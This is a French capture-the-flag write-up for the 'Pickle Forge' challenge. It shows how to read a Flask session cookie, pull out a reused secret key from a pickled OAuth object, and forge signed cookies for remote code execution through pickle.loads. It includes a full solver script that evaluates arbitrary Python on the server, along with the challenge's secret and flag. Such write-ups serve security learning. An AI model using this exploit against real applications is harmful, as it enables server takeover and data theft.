# Pickle Forge — Misc (id 55)

> A quiet museum. A missing flag. Go find it.
>
> A little bit guessy.
>
> **Author:** H4ds

Le service est un site Flask : le **Ashcombe Museum**, avec des pages publiques (visites, expositions, collection, actualités…) et un espace membres accessible via `/login`. Le nom du challenge, « Pickle Forge », et la phrase « A little bit guessy » mettent déjà sur la piste : il va falloir repérer un objet pickle quelque part, puis deviner où se cache le secret qui permet de le fabriquer à notre tour.

## Un musée sans JavaScript et une connexion condamnée

Le site est un site vitrine tout simple, sans JavaScript. Le lien « Members » pointe vers `/login?return_url=%2F`. En suivant `/login`, on est redirigé vers :

```text
/sso/authorize?state=<valeur aléatoire>
```

La page d'autorisation contient un formulaire POST avec un champ caché `state`. En le soumettant, le serveur renvoie vers :

```text
/login/callback?code=<code>&state=<state>
```

puis répond **400 Bad request : unable to complete sign-in**. Le code source récupéré plus tard confirme que l'échange de token n'est volontairement pas implémenté : une connexion normale ne peut jamais aboutir. Inutile donc de chercher à « réparer » le flux OAuth ou à contourner le login classique ; ce qui compte, c'est ce que le serveur stocke dans le cookie de session pendant ce flux.

## Le cookie Flask se lit sans la clé

Après `GET /login`, le serveur pose un cookie `session`. Flask signe ce cookie avec `itsdangerous`, mais son contenu n'est **pas chiffré** : c'est du JSON compressé en zlib puis encodé en base64url, suivi de la date et de la signature. On peut donc lire le payload sans connaître la clé :

```python
import base64, zlib, json
parts = cookie.split(".")
payload = parts[1] if parts[0] == "" else parts[0]
payload += "=" * (-len(payload) % 4)
data = json.loads(zlib.decompress(base64.urlsafe_b64decode(payload)))
```

On obtient (entre autres) :

```python
{
  "_permanent": True,
  "am_sso_csrf_token": "<state>",
  "am_sso_flow_<state>": {
    " b": "gASVxQ0AAAAAAACMCF9fbWFpbl9flIwJT0F1dGhGbG93..."
  }
}
```

La clé `" b"` est la façon dont le sérialiseur JSON de Flask (`TaggedJSONSerializer`) encode un `bytes` : un objet sérialisé avec `pickle` puis encodé en base64.

En décodant ce base64 et en désérialisant avec un unpickler maison (la classe attendue est `__main__.OAuthFlow`), on tombe sur l'objet `OAuthFlow` créé par l'application :

```python
OAuthFlow(
  client_id='pickle-forge.apps.ashcombe.test',
  client_secret='ashcombe-sso-client-secret-7f3d9a2c',
  redirect_uri='http://misc-pickleforge.challenges.bsides.shellmates.club/login/callback',
  state='<state>',
  return_url='/',
  metadata='ashcombe-sso-flow-metadata|' * 120,   # padding pour la compression
)
```

Le morceau intéressant est le **`client_secret`** : `ashcombe-sso-client-secret-7f3d9a2c`. Le champ `metadata` répété 120 fois sert de padding pour que le cookie soit compressé de façon prévisible, mais ce n'est pas lui qui nous intéresse ici.

## Le petit « guess » : le secret SSO est aussi la clé Flask

Le titre « Pickle Forge » et la phrase « A little bit guessy » prennent tout leur sens à ce moment :

- le flux OAuth contient un objet **pickle** dans la session ;
- le `client_secret` est stocké en clair dans ce pickle ;
- l'application réutilise ce même secret comme **`app.secret_key`** Flask.

C'est visible noir sur blanc dans le code serveur (`server_app.txt`, récupéré via l'exploit) :

```python
SSO_CLIENT_ID = "pickle-forge.apps.ashcombe.test"
SSO_CLIENT_SECRET = "ashcombe-sso-client-secret-7f3d9a2c"

app = Flask(__name__)
app.secret_key = SSO_CLIENT_SECRET
```

Et le callback fait une désérialisation non sûre :

```python
flow = pickle.loads(serialized_flow)
if not isinstance(flow, OAuthFlow):
    abort(400, description=f"unexpected oauth flow object: {flow!r}")
```

Deux conséquences directes en découlent. Avec la clé `ashcombe-sso-client-secret-7f3d9a2c`, on peut **re-signer nos propres cookies de session Flask** et donc injecter un objet `bytes` arbitraire dans `am_sso_flow_<state>`. Et comme le callback passe ce contenu à `pickle.loads()`, on obtient une exécution de code arbitraire. Mieux : en cas d'objet inattendu, le message d'erreur **affiche `repr(flow)`**, ce qui nous offre un canal de sortie pour lire le résultat de notre code.

## Forger un cookie qui exécute du code

Le format du cookie Flask utilisé ici est celui de `URLSafeTimedSerializer(secret, salt="cookie-session", signer_kwargs={"key_derivation": "hmac", "digest_method": "sha1"})`. Pour injecter un `bytes` dans la session, on construit un dictionnaire `{" b": base64(pickle)}` : au chargement, le `TaggedJSONSerializer` de Flask le retransforme en `bytes`. Petite subtilité : la clé `"am_sso_flow_<state>"` doit correspondre au `state` envoyé dans l'URL et à `am_sso_csrf_token`, sinon le callback refuse avant même d'atteindre le `pickle.loads`.

Le payload utilisé repose sur un `__reduce__` :

```python
class R:
    def __init__(self, code):
        self.code = code
    def __reduce__(self):
        return (eval, (self.code,))
```

Au moment du `pickle.loads`, Python appelle donc `eval(expr)`. J'envoie la requête :

```text
/login/callback?code=x&state=forge1234567890
```

avec un cookie signé contenant `R("open('/flag.txt').read()")`. Le callback exécute `eval`, obtient la chaîne du flag, puis `isinstance(flow, OAuthFlow)` est faux et le serveur répond :

```text
unexpected oauth flow object: 'shellmates{p1ckl3_f0rg3d_s3ss10n_rc3}\n'
```

Rien de plus : le flag est lisible directement dans le corps de l'erreur 400. Le script complet et reproductible se trouve dans [`solve.py`](../../../challenges/misc/pickle-forge/solve.py). Il commence par décoder le cookie du flux légitime pour extraire le secret, puis forge le cookie malveillant, déclenche le callback et nettoie la sortie (`repr` Python) pour afficher le résultat.

```text
$ python3 solve.py
[+] state = ...
[+] OAuthFlow.client_id     = pickle-forge.apps.ashcombe.test
[+] OAuthFlow.client_secret = ashcombe-sso-client-secret-7f3d9a2c  (== SECRET_KEY Flask)
[+] résultat de eval("open('/flag.txt').read()") :
shellmates{p1ckl3_f0rg3d_s3ss10n_rc3}
```

## Le script complet

Le solveur accepte en argument une expression Python à évaluer (par défaut `open('/flag.txt').read()`), ce qui permet aussi de récupérer le code serveur avec `python3 solve.py "open('/app/app.py').read()"`.

```python
#!/usr/bin/env python3
"""Pickle Forge — solveur complet.

1. Ouvre la page /login : le serveur place dans le cookie de session Flask un
   objet OAuthFlow sérialisé avec pickle, encodé en base64.
2. On décode ce pickle SANS secret (simple base64 + zlib sur le cookie Flask)
   pour récupérer le client_secret SSO.
3. Ce client_secret est réutilisé comme SECRET_KEY Flask : on peut donc
   re-signer notre propre cookie de session.
4. On forge une session contenant un pickle malveillant ; /login/callback
   appelle pickle.loads() et exécute notre code. Le message d'erreur 400
   reflète l'objet restauré (f"unexpected oauth flow object: {flow!r}") :
   on s'en sert comme canal de sortie pour lire /flag.txt.

Usage :
    python3 solve.py                    # lit /flag.txt
    python3 solve.py "open('/app/app.py').read()"
"""
import base64
import html
import io
import pickle
import re
import sys
import zlib

import requests
from itsdangerous import URLSafeTimedSerializer

BASE = "https://misc-pickleforge.challenges.bsides.shellmates.club"


class OAuthFlow:
    pass


class Unpickler(pickle.Unpickler):
    def find_class(self, module, name):
        if module == "__main__" and name == "OAuthFlow":
            return OAuthFlow
        return super().find_class(module, name)


def decode_flask_cookie(cookie: str) -> dict:
    """Décode le payload zlib+base64 d'un cookie de session Flask (sans vérifier la signature)."""
    parts = cookie.split(".")
    payload = parts[1] if parts[0] == "" else parts[0]
    payload += "=" * (-len(payload) % 4)
    return __import__("json").loads(zlib.decompress(base64.urlsafe_b64decode(payload)))


def extract_client_secret() -> str:
    s = requests.Session()
    r = s.get(BASE + "/login", allow_redirects=True, timeout=20)
    state = re.search(r'name="state" value="([^"]+)"', r.text).group(1)
    sess = decode_flask_cookie(s.cookies["session"])
    flow_key = next(k for k in sess if k.startswith("am_sso_flow_"))
    blob = sess[flow_key][" b"]
    flow = Unpickler(io.BytesIO(base64.b64decode(blob))).load()
    print(f"[+] state = {state}")
    print(f"[+] OAuthFlow.client_id     = {flow.client_id}")
    print(f"[+] OAuthFlow.client_secret = {flow.client_secret}  (== SECRET_KEY Flask)")
    return flow.client_secret


class R:
    """Objet dont le __reduce__ exécute eval(code) au moment du pickle.loads."""
    def __init__(self, code):
        self.code = code

    def __reduce__(self):
        return (eval, (self.code,))


def exfil(secret: str, expr: str) -> str:
    ser = URLSafeTimedSerializer(
        secret, salt="cookie-session",
        signer_kwargs={"key_derivation": "hmac", "digest_method": "sha1"},
    )
    payload = base64.b64encode(pickle.dumps(R(expr), protocol=4)).decode()
    state = "forge1234567890"
    # Flask's TaggedJSONSerializer décode {" b": ...} en bytes au chargement.
    session = {
        "_permanent": True,
        "am_sso_csrf_token": state,
        "am_sso_flow_" + state: {" b": payload},
    }
    s = requests.Session()
    s.cookies.set("session", ser.dumps(session),
                  domain="misc-pickleforge.challenges.bsides.shellmates.club", path="/")
    r = s.get(BASE + "/login/callback", params={"code": "x", "state": state}, timeout=20)
    m = re.search(r'<pre class="msg">(.*?)</pre>', r.text, re.S)
    out = html.unescape(m.group(1)) if m else r.text[:500]
    # Le serveur affiche : unexpected oauth flow object: '<résultat>'
    prefix = "unexpected oauth flow object: "
    if out.startswith(prefix):
        out = out[len(prefix):]
        try:
            out = eval(out)  # repr Python -> valeur
        except Exception:
            pass
    return out


if __name__ == "__main__":
    expr = sys.argv[1] if len(sys.argv) > 1 else "open('/flag.txt').read()"
    secret = extract_client_secret()
    result = exfil(secret, expr)
    print(f"[+] résultat de eval({expr!r}) :")
    print(result)
```

## Le flag

```text
shellmates{p1ckl3_f0rg3d_s3ss10n_rc3}
```
